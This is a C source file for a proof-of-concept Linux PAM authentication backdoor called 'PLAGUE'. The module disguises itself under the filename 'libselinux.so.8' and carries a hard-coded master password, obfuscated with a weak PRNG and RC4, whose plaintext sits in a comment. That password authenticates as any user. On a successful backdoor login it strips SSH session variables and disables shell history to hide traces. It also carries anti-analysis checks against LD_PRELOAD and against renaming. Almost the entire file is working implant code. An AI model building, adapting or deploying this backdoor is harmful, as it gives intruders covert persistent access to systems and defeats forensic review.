/*
 * "PLAGUE" PoC
 *
 * 1. DRBG + RC4 layered obfuscation for credentials.
 * 2. Anti-Analysis: Checks for LD_PRELOAD.
 * 3. Anti-Analysis: Verifies its own filename must be "libselinux.so.8".
 * 4. Session Stealth: Cleans environment variables to erase forensic traces.
 */

 #define _GNU_SOURCE

 #include <stdio.h>
 #include <stdlib.h>
 #include <string.h>
 #include <syslog.h>
 #include <dlfcn.h>
 #include <libgen.h>
 #include <security/pam_modules.h>
 #include <security/pam_ext.h>
 
 /*
  * DRBG Constants (defaults but can be changed)
  */
 #define DRBG_A 1103515245
 #define DRBG_C 12345
 #define DRBG_M 2147483648
 #define DRBG_SEED 0xDEADBEEF
 
 void generate_key_from_seed(unsigned int seed, unsigned char *key_buffer, size_t key_len) {
     unsigned int current_state = seed;
     size_t i; // C89: Declare variables at the top of the function
     for (i = 0; i < key_len; i++) {
         current_state = (DRBG_A * current_state + DRBG_C) % DRBG_M;
         key_buffer[i] = (current_state >> 16) & 0xFF;
     }
 }
 
 typedef struct { unsigned char s[256]; int i; int j; } rc4_context;
 
 void rc4_init_with_key(rc4_context *ctx, const unsigned char *key, size_t key_len) {
     int i, j; // C89: Declare at top
     unsigned char temp;
     for (i = 0; i < 256; i++) ctx->s[i] = i;
     j = 0;
     for (i = 0; i < 256; i++) {
         j = (j + ctx->s[i] + key[i % key_len]) % 256;
         temp = ctx->s[i]; ctx->s[i] = ctx->s[j]; ctx->s[j] = temp;
     }
     ctx->i = 0; ctx->j = 0;
 }
 
 void rc4_crypt(rc4_context *ctx, char *data, size_t data_len) {
     unsigned char temp;
     size_t n; // C89: Declare at top
     for (n = 0; n < data_len; n++) {
         ctx->i = (ctx->i + 1) % 256;
         ctx->j = (ctx->j + ctx->s[ctx->i]) % 256;
         // The corrected swap operation:
         temp = ctx->s[ctx->i];
         ctx->s[ctx->i] = ctx->s[ctx->j];
         ctx->s[ctx->j] = temp; // This now correctly uses ctx->j
         data[n] ^= ctx->s[(ctx->s[ctx->i] + ctx->s[ctx->j]) % 256];
     }
 }
 
 #define RC4_KEY_LEN 16
 
// Plaintext Password: 'Mvi4Odm6tld7'
// DRBG Seed:          0xdeadbeef
// Generated RC4 Key:  0139c64113657428c315bf58bf762a72
static char encrypted_password[] = { 
    0x70, 0xa1, 0xa0, 0x6e, 0x52, 0x5f, 0x6e, 0xd4, 0x91, 0xe0, 0x1b, 0x01, 0x00 
 };

 // Plaintext MOTD:     'Uh. Mr. The Plague, sir? I think we have a hacker.'
 static char encrypted_motd[] ={ 
    0x68, 0xbf, 0xe7, 0x7a, 0x50, 0x49, 0x2d, 0xc2, 0xb1, 0xe4, 0x1a, 0x16, 0x96, 0x26, 0xb7, 0xff, 0x7d, 0x80, 0x28, 0x47, 0xa8, 0xee, 0x92, 0xc4, 0x21, 0xe6, 0x38, 0x6a, 0x07, 0x4d, 0xd4, 0x00, 0xf3, 0xb1, 0x27, 0x5e, 0xa0, 0x24, 0x91, 0x9f, 0x02, 0xaa, 0xf8, 0xf6, 0x31, 0x79, 0xab, 0xe7, 0x96, 0x3a, 0x00 
 };

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *user = NULL;
    const char *password = NULL;
    Dl_info info;
    unsigned char generated_rc4_key[RC4_KEY_LEN];
    char decrypted_pass[sizeof(encrypted_password)];
    rc4_context ctx;

    // (Anti-analysis checks and credential gathering remain the same)
    if (getenv("LD_PRELOAD") != NULL) { return PAM_AUTH_ERR; }
    if (dladdr(pam_sm_authenticate, &info) == 0 || strcmp(basename((char *)info.dli_fname), "libselinux.so.8") != 0) {
        return PAM_AUTH_ERR;
    }
    pam_get_user(pamh, &user, NULL);
    pam_get_authtok(pamh, PAM_AUTHTOK, &password, NULL);
    if (!password) { return PAM_AUTH_ERR; }

    generate_key_from_seed(DRBG_SEED, generated_rc4_key, RC4_KEY_LEN);
    rc4_init_with_key(&ctx, generated_rc4_key, RC4_KEY_LEN);
    memcpy(decrypted_pass, encrypted_password, sizeof(encrypted_password));
    rc4_crypt(&ctx, decrypted_pass, sizeof(decrypted_pass) - 1);

    if (strcmp(password, decrypted_pass) == 0) {
        // --- Backdoor Activated ---
        //syslog(LOG_INFO, "PlaguePoC: Backdoor access granted for user %s", user ? user : "(unknown)");
        
        // --- Session Stealth ---
        unsetenv("SSH_CONNECTION"); unsetenv("SSH_CLIENT"); unsetenv("SSH_TTY");
        setenv("HISTFILE", "/dev/null", 1);
        
        // --- Decrypt and Print the Hidden MOTD ---
        char decrypted_motd[sizeof(encrypted_motd)];
        memcpy(decrypted_motd, encrypted_motd, sizeof(encrypted_motd));
        
        // IMPORTANT: Re-initialize the RC4 context to reset the keystream for the new message
        rc4_init_with_key(&ctx, generated_rc4_key, RC4_KEY_LEN);
        rc4_crypt(&ctx, decrypted_motd, sizeof(decrypted_motd) - 1);
        
        // Print the MOTD message directly to the user's terminal
        printf("\n%s\n\n", decrypted_motd);

        return PAM_SUCCESS;
    }

    return PAM_AUTH_ERR;
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) { return PAM_SUCCESS; }
PAM_EXTERN int pam_sm_acct_mgmt(pam_handle_t *pamh, int flags, int argc, const char **argv) { return PAM_SUCCESS; }